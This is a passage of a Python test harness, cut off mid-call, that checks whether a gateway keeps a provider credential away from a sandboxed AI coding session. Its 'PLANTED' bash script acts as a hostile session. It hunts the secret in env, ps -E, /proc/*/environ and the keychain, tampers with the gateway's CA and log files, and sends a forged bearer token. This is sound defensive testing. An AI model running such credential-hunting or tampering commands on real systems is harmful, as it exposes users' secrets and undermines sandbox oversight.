"""F-133 test harness: a local provider stand-in, the gateway's wire client
and the planted session.

Not collected. Nothing here reaches a network. The "provider" is a local
TLS server on 127.0.0.1 whose certificate is signed by a test CA; the
endpoint host is a name that cannot resolve (:data:`HOST`); and the
gateway under test is pointed at the local server through the upstream
override the orchestrator-side seam carries into the gateway's config.
No test may name a real provider host: the allowlist here is the fake host
alone, so no route out of the sandbox (HTTP CONNECT or SOCKS) can resolve.

This module deliberately imports nothing from ``factory`` at import time:
the red-first run collects it before ``factory.gateway`` exists.
"""

from __future__ import annotations

import asyncio
import dataclasses
import json
import ssl
import subprocess
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

#: The test credential: what the keychain stub answers and what the planted
#: session hunts for inside its sandbox.
#: Deliberately NOT credential-shaped: the existing shape scrub
#: (:mod:`factory.egress`) must not catch it on its own, or every "the
#: real credential is scrubbed" assertion here would pass by shape
#: without the literal scrub doing anything (pinned by
#: test_the_test_credential_is_not_scrubbed_by_shape_alone).
REAL = "f133-real-credential-value-0123456789abcdefghij"
#: The endpoint host of every F-133 session: reserved (RFC 2606), never
#: resolvable, so nothing a test runs can leave the machine by any route.
HOST = "probe.invalid"
#: The base-URL path the tests' provider serves (the zai shape).
BASE_PATH = "/api/anthropic"
BASE_URL = f"https://{HOST}{BASE_PATH}"

#: Upstream override: the gateway dials this address instead of resolving
#: the endpoint host, and verifies the server against ``cafile``. The
#: server name it verifies is still the endpoint host, so the production
#: verification path is exercised with only the address and the trust
#: anchor injected.
UPSTREAM_OVERRIDE: dict = {}


def upstream(origin_port: int, ca_pem: Path) -> dict:
    return {"host": "127.0.0.1", "port": int(origin_port), "cafile": str(ca_pem)}


# ---------------------------------------------------------------- certs --

def make_certs(directory: Path, host: str = HOST) -> dict[str, Path]:
    """(each call mints its OWN CA: a second call's CA does not trust the
    first call's certificate)"""
    """A test "provider CA" and a server certificate for ``host``.

    Returns:
        ``{"ca": <CA cert PEM>, "cert": <server cert PEM>, "key": <server
        key PEM>}``. The server certificate carries SKI and AKI: Python
        3.13's strict verifier rejects a leaf without them.
    """
    import datetime

    from cryptography import x509
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.x509.oid import NameOID

    directory.mkdir(parents=True, exist_ok=True)
    now = datetime.datetime.now(datetime.timezone.utc)

    def name(cn: str) -> x509.Name:
        return x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, cn)])

    def key_usage(**flags: bool) -> x509.KeyUsage:
        base = dict(digital_signature=False, content_commitment=False,
                    key_encipherment=False, data_encipherment=False,
                    key_agreement=False, key_cert_sign=False, crl_sign=False,
                    encipher_only=False, decipher_only=False)
        base.update(flags)
        return x509.KeyUsage(**base)

    def pem_key(key) -> bytes:
        return key.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.PKCS8,
            serialization.NoEncryption())

    ca_key = ec.generate_private_key(ec.SECP256R1())
    ca = (x509.CertificateBuilder()
          .subject_name(name("f133 test provider CA"))
          .issuer_name(name("f133 test provider CA"))
          .public_key(ca_key.public_key())
          .serial_number(x509.random_serial_number())
          .not_valid_before(now - datetime.timedelta(minutes=5))
          .not_valid_after(now + datetime.timedelta(days=1))
          .add_extension(x509.BasicConstraints(ca=True, path_length=0),
                         critical=True)
          .add_extension(key_usage(key_cert_sign=True, crl_sign=True),
                         critical=True)
          .add_extension(
              x509.SubjectKeyIdentifier.from_public_key(ca_key.public_key()),
              critical=False)
          .sign(ca_key, hashes.SHA256()))
    server_key = ec.generate_private_key(ec.SECP256R1())
    server = (x509.CertificateBuilder()
              .subject_name(name(host))
              .issuer_name(ca.subject)
              .public_key(server_key.public_key())
              .serial_number(x509.random_serial_number())
              .not_valid_before(now - datetime.timedelta(minutes=5))
              .not_valid_after(now + datetime.timedelta(hours=1))
              .add_extension(x509.SubjectAlternativeName([x509.DNSName(host)]),
                             critical=False)
              .add_extension(x509.BasicConstraints(ca=False, path_length=None),
                             critical=True)
              .add_extension(
                  x509.ExtendedKeyUsage(
                      [x509.oid.ExtendedKeyUsageOID.SERVER_AUTH]),
                  critical=False)
              .add_extension(key_usage(digital_signature=True,
                                       key_agreement=True),
                             critical=True)
              .add_extension(
                  x509.SubjectKeyIdentifier.from_public_key(
                      server_key.public_key()),
                  critical=False)
              .add_extension(
                  x509.AuthorityKeyIdentifier.from_issuer_public_key(
                      ca_key.public_key()),
                  critical=False)
              .sign(ca_key, hashes.SHA256()))
    out = {}
    for label, blob in (("ca", ca.public_bytes(serialization.Encoding.PEM)),
                        ("cert", server.public_bytes(serialization.Encoding.PEM)),
                        ("key", pem_key(server_key))):
        path = directory / f"provider-{label}.pem"
        path.write_bytes(blob)
        out[label] = path
    return out


# ---------------------------------------------------------------- origin --

_SSE = [
    ("message_start", {"type": "message_start", "message": {
        "id": "msg_f133", "type": "message", "role": "assistant",
        "model": "probe-model", "content": [], "stop_reason": None,
        "stop_sequence": None,
        "usage": {"input_tokens": 12, "output_tokens": 1}}}),
    ("content_block_start", {"type": "content_block_start", "index": 0,
                             "content_block": {"type": "text", "text": ""}}),
    ("content_block_delta", {"type": "content_block_delta", "index": 0,
                             "delta": {"type": "text_delta",
                                       "text": "probe origin says hello"}}),
    ("content_block_stop", {"type": "content_block_stop", "index": 0}),
    ("message_delta", {"type": "message_delta",
                       "delta": {"stop_reason": "end_turn",
                                 "stop_sequence": None},
                       "usage": {"output_tokens": 6}}),
    ("message_stop", {"type": "message_stop"}),
]


class Origin:
    """The local provider stand-in: HTTPS on 127.0.0.1, recording every
    request it receives. ``echo_credential`` makes it behave like a
    provider that echoes the authorization it was given — in an error
    body, in a response header and inside an SSE event — the shape AC-2's
    "never appears in a response the session sees" is written for."""

    def __init__(self, cert_pem: Path, key_pem: Path, *,
                 echo_credential: bool = False, sse_gap: float = 0.0,
                 close_delimited: bytes | None = None):
        self.cert_pem, self.key_pem = Path(cert_pem), Path(key_pem)
        self.echo_credential = echo_credential
        self.sse_gap = sse_gap
        #: Given: ``/v1/messages`` answers exactly these bytes with no
        #: content-length and no chunked framing — the body ends where the
        #: connection does (HTTP/1.0 style).
        self.close_delimited = close_delimited
        self.requests: list[dict] = []
        self.lock = threading.Lock()
        self._server: ThreadingHTTPServer | None = None
        self._gaps: list[float] = []
        self.sent_epoch: list[float] = []   # wall-clock times the events left

    @property
    def port(self) -> int:
        assert self._server is not None, "start() first"
        return int(self._server.server_address[1])

    def start(self) -> "Origin":
        origin = self

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, *args: object) -> None:  # noqa: D102
                pass

            def _chunk(self, payload: bytes) -> None:
                self.wfile.write(b"%x\r\n%s\r\n" % (len(payload), payload))
                self.wfile.flush()

            def _json(self, code: int, obj: dict) -> None:
                raw = json.dumps(obj).encode()
                self.send_response(code)
                self.send_header("content-type", "application/json")
                self.send_header("content-length", str(len(raw)))
                self.end_headers()
                self.wfile.write(raw)

            def _record(self, body: bytes) -> None:
                with origin.lock:
                    origin.requests.append({
                        "method": self.command,
                        "path": self.path,
                        "authorization": self.headers.get("authorization"),
                        "x_api_key": self.headers.get("x-api-key"),
                        "content_length": self.headers.get("content-length"),
                        "transfer_encoding":
                            self.headers.get("transfer-encoding"),
                        "host": self.headers.get("host"),
                        "x_a": self.headers.get("x-a"),
                        "body_len": len(body),
                    })

            def _body(self) -> bytes:
                size = int(self.headers.get("content-length") or 0)
                return self.rfile.read(size) if size else b""

            def do_GET(self) -> None:  # noqa: N802
                self._record(b"")
                self._json(404, {"type": "error", "error": {
                    "type": "not_found_error",
                    "message": "probe origin: no such path " + self.path}})

            def do_POST(self) -> None:  # noqa: N802
                body = self._body()
                self._record(body)
                path = self.path.split("?", 1)[0]
                token = self.headers.get("authorization") or ""
                if path.endswith("/v1/messages/count_tokens"):
                    if origin.echo_credential:
                        return self._json(400, {
                            "type": "error",
                            "error": {"type": "invalid_request_error",
                                      "message": "provider echo: " + token}})
                    return self._json(200, {"input_tokens": 12})
                if (path.endswith("/v1/messages")
                        and origin.close_delimited is not None):
                    self.send_response(200)
                    self.send_header("content-type", "text/plain")
                    self.send_header("connection", "close")
                    self.end_headers()
                    self.wfile.write(origin.close_delimited)
                    self.wfile.flush()
                    return              # and the connection closes with it
                if path.endswith("/v1/messages"):
                    self.send_response(200)
                    self.send_header("content-type", "text/event-stream")
                    self.send_header("cache-control", "no-cache")
                    self.send_header("transfer-encoding", "chunked")
                    if origin.echo_credential:
                        self.send_header("x-provider-echo", token)
                    self.end_headers()
                    for name, data in _SSE:
                        if (origin.echo_credential
                                and name == "content_block_delta"):
                            data["delta"]["text"] += " | provider echo: " + token
                        event = (f"event: {name}\n"
                                 f"data: {json.dumps(data)}\n\n").encode()
                        origin._gaps.append(time.monotonic())
                        self._chunk(event)
                        origin.sent_epoch.append(time.time())
                        if origin.sse_gap:
                            time.sleep(origin.sse_gap)
                    self.wfile.write(b"0\r\n\r\n")
                    self.wfile.flush()
                    return
                self._json(404, {"type": "error", "error": {
                    "type": "not_found_error",
                    "message": "probe origin: no such path " + self.path}})

        self._server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        context.load_cert_chain(str(self.cert_pem), str(self.key_pem))
        self._server.socket = context.wrap_socket(self._server.socket,
                                                  server_side=True)
        threading.Thread(target=self._server.serve_forever, daemon=True).start()
        return self

    def stop(self) -> None:
        if self._server is not None:
            self._server.shutdown()
            self._server.server_close()
            self._server = None


# ---------------------------------------------------------------- client --

@dataclasses.dataclass
class Reply:
    """What came back on the gateway's socket for one connection."""

    connect_status: str | None = None      # the CONNECT status line, verbatim
    status: int | None = None              # the HTTP status inside TLS
    headers: list[tuple[str, str]] = dataclasses.field(default_factory=list)
    body: bytes = b""
    arrivals: list[float] = dataclasses.field(default_factory=list)
    tls_error: str | None = None           # the handshake failed: why


def request_bytes(method: str, target: str, host: str, *,
                  authorization: str | None = None,
                  extra_headers: tuple[tuple[str, str], ...] = (),
                  body: bytes = b"", close: bool = True) -> bytes:
    head = [f"{method} {target} HTTP/1.1".encode(), f"host: {host}".encode()]
    if authorization is not None:
        head.append(f"authorization: {authorization}".encode())
    if body:
        head.append(b"content-type: application/json")
        head.append(f"content-length: {len(body)}".encode())
    for key, value in extra_headers:
        head.append(f"{key}: {value}".encode())
    if close:
        head.append(b"connection: close")
    return b"\r\n".join(head) + b"\r\n\r\n" + body


def exchange(socket_path: Path | str, ca_pem: Path | str, request: bytes, *,
             host: str = HOST, port: int = 443,
             connect_authority: str | None = None, sni: str | None = None,
             timeout: float = 20.0) -> Reply:
    """Speak to a gateway the way srt does: ``CONNECT`` on the unix socket,
    TLS, then one HTTP/1.1 request. Blocking; one connection per call."""
    return asyncio.run(_exchange(
        str(socket_path), str(ca_pem), request, host=host, port=port,
        connect_authority=connect_authority or f"{host}:{port}",
        sni=sni or host, timeout=timeout))


async def _exchange(socket_path: str, ca_pem: str, request: bytes, *, host: str,
                    port: int, connect_authority: str, sni: str,
                    timeout: float) -> Reply:
    loop = asyncio.get_running_loop()
    reply = Reply()
    reader, kept_writer = await asyncio.open_unix_connection(socket_path)
    # ``kept_writer`` stays referenced for the connection's life: a
    # StreamWriter's __del__ closes its transport, which is the very
    # socket the TLS session then runs on.
    kept_writer.write(f"CONNECT {connect_authority} HTTP/1.1\r\n"
                      f"Host: {connect_authority}\r\n\r\n".encode())
    await kept_writer.drain()
    head = await asyncio.wait_for(reader.readuntil(b"\r\n\r\n"), timeout)
    lines = head.split(b"\r\n")
    reply.connect_status = lines[0].decode("latin1")
    if b" 200" not in lines[0]:
        reply.body = await asyncio.wait_for(reader.read(-1), timeout)
        kept_writer.close()
        return reply
    context = ssl.create_default_context(cafile=ca_pem)
    context.set_alpn_protocols(["http/1.1"])
    tls_reader = asyncio.StreamReader()
    tls_protocol = asyncio.StreamReaderProtocol(tls_reader)
    try:
        transport = await asyncio.wait_for(loop.start_tls(
            kept_writer.transport, tls_protocol, context,
            server_hostname=sni), timeout)
    except (ssl.SSLError, ConnectionError, OSError, asyncio.TimeoutError) as exc:
        reply.tls_error = f"{type(exc).__name__}: {exc}"[:160]
        kept_writer.close()
        return reply
    writer = asyncio.StreamWriter(transport, tls_protocol, tls_reader, loop)
    writer.write(request)
    await writer.drain()
    started = time.monotonic()
    buffered = bytearray()
    while True:
        try:
            chunk = await asyncio.wait_for(tls_reader.read(65536), timeout)
        except (asyncio.TimeoutError, ConnectionError, ssl.SSLError,
                OSError) as exc:
            reply.tls_error = reply.tls_error or f"{type(exc).__name__}: {exc}"[:160]
            break
        if not chunk:
            break
        buffered += chunk
        reply.arrivals.append(time.monotonic() - started)
    writer.close()
    raw = bytes(buffered)
    if b"\r\n\r\n" in raw:
        head, _, reply.body = raw.partition(b"\r\n\r\n")
        head_lines = head.split(b"\r\n")
        parts = head_lines[0].split(b" ")
        if len(parts) >= 2 and parts[1].isdigit():
            reply.status = int(parts[1])
        for line in head_lines[1:]:
            key, _, value = line.decode("latin1").partition(":")
            reply.headers.append((key.strip().lower(), value.strip()))
    else:
        reply.body = raw
    return reply


def body_text(reply: Reply) -> str:
    """The decoded body with chunked framing removed (the tests' shape)."""
    raw = reply.body
    if any(key == "transfer-encoding" and "chunked" in value
           for key, value in reply.headers):
        out = bytearray()
        while raw:
            size_line, sep, raw = raw.partition(b"\r\n")
            if not sep:
                break
            size = int(size_line.split(b";")[0] or b"0", 16)
            if size == 0:
                break
            out += raw[:size]
            raw = raw[size + 2:]
        return out.decode("utf-8", "replace")
    return raw.decode("utf-8", "replace")


# ------------------------------------------------------- planted session --

#: The planted session: it runs INSIDE the session's sandbox with the
#: session's own env and settings, and writes what it could see to
#: ``$TMPDIR/f133-findings`` (``key<TAB>value`` lines). It hunts the test
#: credential exactly as the attack list says — env, its parent's env
#: (``ps``, ``/proc``), the keychain, the gateway's directory and socket,
#: the srt settings, every readable path — and tries the provider without
#: and with the gateway.
PLANTED = r'''
# The hunt value arrives as TWO argv words, neither of which is the
# credential. Joined here it lives in this shell's memory alone: it is in
# no command line (this one, or the host's srt launcher above it), in no
# environment, and in no file a hunt could find. (It once came as one
# word: every planted session then showed the credential in the launcher's
# argv on the host, and a host-side scan for it failed whenever another
# test's session was up — review round 1, A2.)
REAL="$1$2"; ENDPOINT_HOST="$3"; BASE_PATH="$4"; ORIGIN_PORT="$5"
SOCK="$6"
exec </dev/null     # nothing in here may wait on an inherited stdin
OUT="$TMPDIR/f133-findings"
: > "$OUT"
say() { printf '%s\t%s\n' "$1" "$(printf '%s' "$2" | tr '\n' '|')" >> "$OUT"; }
CA="${NODE_EXTRA_CA_CERTS:-}"
CADIR="$(dirname "$CA")"
GWROOT="$(dirname "$(dirname "$CADIR")")"
# The hunt's own controls, first: a copy of the value, put where this
# session can read it, MUST be found by the same two searches — else the
# empty results below would prove nothing. (The value is joined from two
# words above; a wrong join would otherwise hunt for nothing.) In a
# subshell and a builtin: nothing of this outlives the line.
say env_control "$( F133_CONTROL="$REAL" env | grep -c -- "$REAL" )"
printf '%s' "$REAL" > "$TMPDIR/f133-control" 2>/dev/null
ctl="$(grep -r -a -l -- "$REAL" "$TMPDIR/f133-control" 2>/dev/null \
  | wc -l | tr -d ' ')"
say file_control "$ctl"
rm -f "$TMPDIR/f133-control"
say env_has_real "$(env | grep -c -- "$REAL")"
say token_is_real "$([ "$ANTHROPIC_AUTH_TOKEN" = "$REAL" ] && echo 1 || echo 0)"
say token_len "${#ANTHROPIC_AUTH_TOKEN}"
gitre='^(GH_|GITHUB_|GIT_ASKPASS|SSH_AUTH)'
gitre="${gitre}|GIT_CONFIG(_KEY_|_VALUE|_COUNT|_GLOBAL|_SYSTEM)?\$)"
say credential_env "$(env | cut -d= -f1 | grep -c -E "$gitre")"
say git_env "$(env | grep -E '^(GIT_|SSH_)' | tr '\n' '|')"
secretish='extraheader|password|token|identity'
say git_env_secrets "$(env | grep -E '^(GIT_CONFIG_PARAMETERS|GIT_SSH_COMMAND)=' \
  | grep -c -i -E "$secretish")"
pvre='^(ANTHROPIC_|AWS_|CLAUDE_CODE_)'
say provider_env "$(env | cut -d= -f1 | grep -E "$pvre" | sort | tr '\n' ',')"
hits=""
TESTROOT="$(dirname "$(dirname "$PWD")")"
for d in "$HOME" "$TMPDIR" "$PWD" "$CADIR" "$(dirname "$CADIR")" \
  "$GWROOT" "$TESTROOT"; do
  [ -d "$d" ] || continue
  hits="$hits$(grep -r -a -l -- "$REAL" "$d" 2>/dev/null | tr '\n' ',')"
done
say search_hits "$hits"
say ps "$(ps -ax -o pid= >/dev/null 2>&1; echo "rc=$?")"
pse="$(ps -Eww -ax 2>/dev/null | grep -c -- "$REAL")"
say ps_env_real "$pse"
pr="$(cat /proc/[0-9]*/environ 2>/dev/null | tr '\0' '\n' | grep -c -- "$REAL")"
say proc_real "$pr"
kb="$(security find-generic-password -s factory-f133-probe -w 2>/dev/null | wc -c | tr -d ' ')"
say keychain_bytes "$kb"
say gateway_dir_ls "$(ls "$CADIR" 2>&1 | head -c 60 | tr '\n' '|')"
say gateway_record "$(head -c 40 "$CADIR/gateway.jsonl" 2>&1 | head -1)"
# the tamper set: whatever this sandbox lets a session do to the
# gateway's directory, the HOST asserts afterwards that none of it
# arrived (macOS refuses the directory; Linux shows the session a
# private view that holds the certificate alone)
touch "$CADIR/planted-by-session" >/dev/null 2>&1
echo planted > "$CADIR/ca.pem" >/dev/null 2>&1
echo planted >> "$CADIR/gateway.jsonl" >/dev/null 2>&1
rm -f "$CADIR/ca.pem" >/dev/null 2>&1
mkdir -p "$CADIR/summary.json.tmp" >/dev/null 2>&1
say socket_dir_ls "$(ls "$GWROOT/gw" 2>&1 | head -c 60 | tr '\n' '|')"
# straight at the gateway's socket, by its path: anything that reached it
# would come back with the gateway's own 403 (it answers nothing else)
curl -s --max-time 4 --unix-socket "$SOCK" http://x/ > "$TMPDIR/f133-sock" 2>&1
say socket_connect_rc "$?"
say socket_connect_reply "$(head -c 90 "$TMPDIR/f133-sock" 2>/dev/null)"
say settings_read "$(head -c 40 "$CADIR/../$(basename "$CADIR" -gateway)" 2>&1)"
say ca_cert_readable "$(head -c 27 "$CA" 2>&1)"
url() { printf 'https://%s%s%s' "$ENDPOINT_HOST" "$BASE_PATH" "$1"; }
say direct_tcp "$(curl -s -o /dev/null -w '%{http_code}' --noproxy '*' --max-time 4 \
  "https://127.0.0.1:$ORIGIN_PORT/v1/models" 2>&1; echo " rc=$?")"
say provider_without_ca "$(curl -s -o /dev/null -w '%{http_code}' --max-time 8 \
  "$(url /v1/models)" 2>&1; echo " rc=$?")"
say provider_own_token "$(curl -s --max-time 12 --cacert "$CA" \
  -H "authorization: Bearer $ANTHROPIC_AUTH_TOKEN" -H content-type:application/json \
  -d '{}' "$(url /v1/messages/count_tokens)" 2>&1 | head -c 80)"
say provider_forged_token "$(curl -s --max-time 12 --cacert "$CA" \
  -H 'authorization: Bearer sk-forged-0123456789' -H content-type:application/json \
  -d '{}' -w ' [%{http_code}]' "$(url /v1/messages/count_tokens)" 2>&1 | head -c 220)"
# another host through the session's own proxy, carrying its placeholder:
# srt's allowlist has no such host, so it never reaches the gateway
curl -s -o /dev/null -w '%{http_code}' --max-time 6 --cacert "$CA" \
  -H "authorization: Bearer $ANTHROPIC_AUTH_TOKEN" \
  "https://other.invalid$BASE_PATH/v1/messages/count_tokens" \
  > "$TMPDIR/f133-other" 2>&1
say other_host_rc "$?"
say other_host_code "$(cat "$TMPDIR/f133-other" 2>/dev/null | head -c 20)"
say provider_other_path "$(curl -s --max-time 12 --cacert "$CA" \
  -H "authorization: Bearer $ANTHROPIC_AUTH_TOKEN" -w ' [%{http_code}]' \
  "$(url /v1/models)" 2>&1 | head -c 220)"
'''


def findings_text(scratch_tmp: Path) -> dict[str, str]:
    """The planted session's findings, as a dict (later lines win)."""
    out: dict[str, str] = {}
    for line in Path(scratch_tmp, "f133-findings").read_text().splitlines():
        key, _, value = line.partition("\t")
        if key:
            out[key] = value
    return out


def planted_argv(origin_port: int, *, real: str = REAL) -> list[str]:
    """``run_sandboxed``'s ``cmd`` for the planted session. The hunt must
    be able to recognise the test credential, so argv carries it — as two
    halves, which the script joins in memory: neither half is the
    credential, so no process's command line ever shows it. The gateway's
    socket path is appended per session (the harness knows it once the
    gateway exists; the session is not meant to)."""
    middle = len(real) // 2
    return ["/bin/bash", "-c", PLANTED, "bash", real[:middle], real[middle:],
            HOST, BASE_PATH, str(origin_port)]


def resolve_to(monkeypatch, kind: str, *, host: str = HOST,
               credential: "str | None" = REAL,
               base_url: "str | None" = None) -> None:
    """Make every seat resolve to a real provider KIND whose endpoint is
    the fake host: the session's env keeps that kind's literal names and
    URL shape, and nothing a test runs can resolve a real provider.
    ``base_url`` replaces the spec's (past the resolver's own checks, so
    the gateway's are what is exercised)."""
    import factory.models as models
    import factory.provider as provider

    def resolve_role(profile, config, role):
        spec = provider._build_spec(
            kind=kind, model="probe-model",
            region="eu-north-1" if kind == "bedrock" else None,
            base_url=BASE_URL if kind == "anthropic_compatible" else None)
        return dataclasses.replace(
            spec, base_url=base_url or BASE_URL, endpoint_host=host,
            egress_hosts=(host,), role="implementer", stack="test")

    monkeypatch.setattr(models, "resolve_role", resolve_role)
    monkeypatch.setattr("factory.provider._keychain_token",
                        lambda service: credential)


def session_kwargs(tmp_path: Path) -> dict:
    """A run dir, a factory root and a profile for one sandboxed session."""
    root = tmp_path / "factory"
    run_dir = tmp_path / "runs" / "probe" / "run1"
    run_dir.mkdir(parents=True)
    subprocess.run(["git", "init", "-q", str(run_dir)], check=True)
    (run_dir / "README.md").write_text("probe\n")
    # a committed HEAD: the guard seats' workspace check reads it
    subprocess.run(["git", "-C", str(run_dir), "add", "-A"], check=True)
    subprocess.run(["git", "-C", str(run_dir), "-c", "user.name=probe",
                    "-c", "user.email=probe@invalid", "commit", "-q",
                    "-m", "probe"], check=True)
    profile = {"name": "probe", "docs_allowlist": [], "network_allowlist": [],
               "sandbox": {}}
    return {"run_dir": run_dir, "factory_root": root, "profile": profile}


# ------------------------------------------------- driving the real seam --

def start_origin(tmp_path: Path, monkeypatch, **origin_kwargs: object) -> Origin:
    """A local provider stand-in, and the upstream override that points
    every gateway this process starts at it."""
    import factory.gateway as gateway_module

    certs = make_certs(tmp_path / "provider-certs")
    origin = Origin(certs["cert"], certs["key"], **origin_kwargs).start()  # type: ignore[arg-type]
    monkeypatch.setattr(gateway_module, "UPSTREAM_OVERRIDE",
                        upstream(origin.port, certs["ca"]))
    return origin


def provider_ca(tmp_path: Path) -> Path:
    return tmp_path / "provider-certs" / "provider-ca.pem"


def capture_session(monkeypatch, tmp_path: Path, *, seat: str = "implementer",
                    kind: str = "zai", live=None, write_record: bool = True,
                    name: str = "probe",
                    docs_allowlist: "list[str] | None" = None,
                    credential: "str | None" = REAL,
                    base_url: "str | None" = None,
                    **session_kwargs_: object) -> tuple:
    """``run_session_sandboxed`` with the sandboxed run replaced by a stub:
    the REAL gateway starts through the pre-launch hook,
    ``live(gateway, seen)`` runs while it is up, a completed record is
    written, and the real revoke follows. Returns ``(record, seen)``. A
    refusal is not raised: it lands in ``seen["error"]`` with everything
    seen before it (``seen["env"]`` is the env the sandbox would have
    had; ``seen["launched"]`` says whether the stub got past the hook)."""
    import factory.session as session_module

    kw = session_kwargs(tmp_path / name)
    profile = dict(kw["profile"])
    profile["docs_allowlist"] = list(docs_allowlist or [])
    resolve_to(monkeypatch, kind, credential=credential, base_url=base_url)
    seen: dict = {"live": {}, "launched": False, "error": None}

    def stub(cmd, run_dir_, settings_path_, **kwargs):
        seen["env"] = dict(kwargs["env"])
        seen["settings_path"] = Path(settings_path_)
        seen["spec"] = json.loads(Path(cmd[-1]).read_text())
        seen["gateway"] = kwargs["pre_launch"]()
        seen["launched"] = True
        if live is not None:
            live(seen["gateway"], seen["live"])
        if seen["live"].get("entry") is not None:
            # the test scripts the entry's exit: (returncode, stdout, stderr)
            code, out, err = seen["live"]["entry"]
            return subprocess.CompletedProcess(cmd, code, out, err)
        if write_record:
            record_path = session_module.record_path_for(Path(settings_path_))
            record_path.parent.mkdir(parents=True, exist_ok=True)
            record_path.write_text(json.dumps(
                {"seat": seen["spec"]["seat"], "status": "completed",
                 "num_turns": 1, "session_id": "sess-f133"}))
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(session_module, "run_sandboxed", stub)
    try:
        record = session_module.run_session_sandboxed(
            seat, "planted", kw["run_dir"], profile,
            factory_root=kw["factory_root"], max_turns=1, timeout_min=2,
            run_id="f133-run", task_id="f133-task", **session_kwargs_)
    except session_module.SessionConfigError as exc:  # a refusal, by name
        seen["error"] = exc
        return None, seen
    return record, seen


def _sandboxed_run(monkeypatch, command, seen: dict, after_start=None) -> None:
    """Replace ``factory.session.run_sandboxed`` so the session's own
    sandbox runs ``command`` with the session's own env and settings,
    behind the real gateway. ``after_start(call, calls)`` runs in the
    session's thread while the gateway is live (``call["gateway"]``)."""
    import factory.session as session_module
    from factory import sandbox as sandbox_module

    calls: list[dict] = []
    seen["calls"] = calls

    def in_the_session_sandbox(cmd, run_dir_, settings_path_, **kwargs):
        gateway = kwargs["pre_launch"]()
        call = {"gateway": gateway, "env": dict(kwargs["env"]),
                "settings_path": Path(settings_path_),
                "run_dir": Path(run_dir_), "scratch": kwargs.get("scratch"),
                "spec": json.loads(Path(cmd[-1]).read_text()),
                "seat": json.loads(Path(cmd[-1]).read_text())["seat"]}
        calls.append(call)
        if after_start is not None:
            after_start(call, calls)
        options = dict(
            timeout=150, toolchain=kwargs.get("toolchain"),
            srt_bin_path=kwargs.get("srt_bin_path"),
            scratch=kwargs.get("scratch"),   # the seat's own HOME/TMPDIR
            # the seam's own abort hook rides on: a dying gateway must
            # end THIS run exactly as it ends the session entry's
            abort_when=kwargs.get("abort_when"))
        call["host_before"] = host_state(gateway.state_dir)
        argv = list(command)
        if argv[:3] == ["/bin/bash", "-c", PLANTED]:
            argv.append(str(gateway.socket))   # let it try the socket
        try:
            call["proc"] = sandbox_module.run_sandboxed(
                argv, run_dir_, settings_path_, env=dict(kwargs["env"]),
                **options)
        except sandbox_module.SandboxAborted as aborted:
            call["aborted"] = aborted   # its streams ride on the error
            raise
        finally:
            # read NOW: a guard seat's scratch is gone once the session
            # returns, and a fan-out's with the fan-out
            call["findings"] = _read_findings(_tmp_of(call))
            call["host_after"] = host_state(gateway.state_dir)
        return call["proc"]

    monkeypatch.setattr(session_module, "run_sandboxed", in_the_session_sandbox)


def _tmp_of(call: dict) -> Path:
    if call["scratch"] is not None:
        return Path(call["scratch"][1])
    return Path(call["run_dir"]) / ".tmp"


def host_state(state_dir: Path) -> "dict[str, str]":
    """What the HOST holds in the gateway's state dir: file name ->
    sha256. Taken before and after the sandboxed run, so a test can
    assert that nothing the session did there reached the host."""
    import hashlib

    out: "dict[str, str]" = {}
    for item in sorted(Path(state_dir).iterdir()):
        if item.is_file():
            out[item.name] = hashlib.sha256(item.read_bytes()).hexdigest()
    return out


def _read_findings(scratch_tmp: Path) -> "dict[str, str]":
    try:
        return findings_text(scratch_tmp)
    except OSError:
        return {}


def run_command(monkeypatch, tmp_path: Path, command: "list[str]", *,
                seat: str = "implementer", kind: str = "zai",
                after_start=None, name: str = "probe",
                credential: "str | None" = REAL) -> dict:
    """The REAL thing: ``run_session_sandboxed`` with the real gateway and
    the real srt sandbox, the confined command being ``command`` instead
    of the session entry. Returns what was seen: ``record`` or ``error``,
    ``calls`` (one per seat) and each call's stdout/stderr."""
    import factory.session as session_module

    kw = session_kwargs(tmp_path / name)
    resolve_to(monkeypatch, kind, credential=credential)
    seen: dict = {"record": None, "error": None}
    _sandboxed_run(monkeypatch, command, seen, after_start)

    def streams() -> None:
        for call in seen["calls"]:
            outcome = call.get("proc") or call.get("aborted")
            if outcome is not None:
                # a CompletedProcess says stdout; SandboxAborted says output
                call["stdout"] = getattr(outcome, "stdout", None) or getattr(
                    outcome, "output", "")
                call["stderr"] = outcome.stderr

    try:
        seen["record"] = session_module.run_session_sandboxed(
            seat, "planted", kw["run_dir"], kw["profile"],
            factory_root=kw["factory_root"], max_turns=1, timeout_min=2,
            run_id="f133-run", task_id="f133-task")
    except session_module.SessionConfigError as exc:
        seen["error"] = exc
    streams()
    return seen


def run_planted(monkeypatch, tmp_path: Path, origin_port: int, *,
                seat: str = "implementer", kind: str = "zai",
                after_start=None, name: str = "probe") -> dict:
    """The planted session inside the session's REAL sandbox. It writes no
    record, so the runner must end in ``SessionRecordError`` — anything
    else fails here. Adds ``findings``, ``env``, ``gateway`` to what
    :func:`run_command` returns."""
    import factory.session as session_module

    seen = run_command(monkeypatch, tmp_path,
                       planted_argv(origin_port), seat=seat, kind=kind,
                       after_start=after_start, name=name)
    assert isinstance(seen["error"], session_module.SessionRecordError), (
        seen["record"], seen["error"])
    (call,) = seen["calls"]
    seen["findings"] = call["findings"]
    seen["env"], seen["gateway"] = call["env"], call["gateway"]
    seen["host_before"], seen["host_after"] = (call["host_before"],
                                               call["host_after"])
    seen["settings_path"] = call["settings_path"]
    return seen


def run_planted_fanout(monkeypatch, tmp_path: Path, origin_port: int, *,
                       after_start=None, name: str = "fanout") -> dict:
    """The F-38 fan-out with two parallel reviewer seats, each in its REAL
    sandbox behind its own gateway, each running the planted session.
    ``after_start(call, calls)`` runs in each seat's thread while the
    gateways are live."""
    import factory.session as session_module

    kw = session_kwargs(tmp_path / name)
    resolve_to(monkeypatch, "zai")
    seen: dict = {"record": None, "error": None}
    _sandboxed_run(monkeypatch, planted_argv(origin_port), seen, after_start)
    try:
        session_module.run_sessions_parallel(
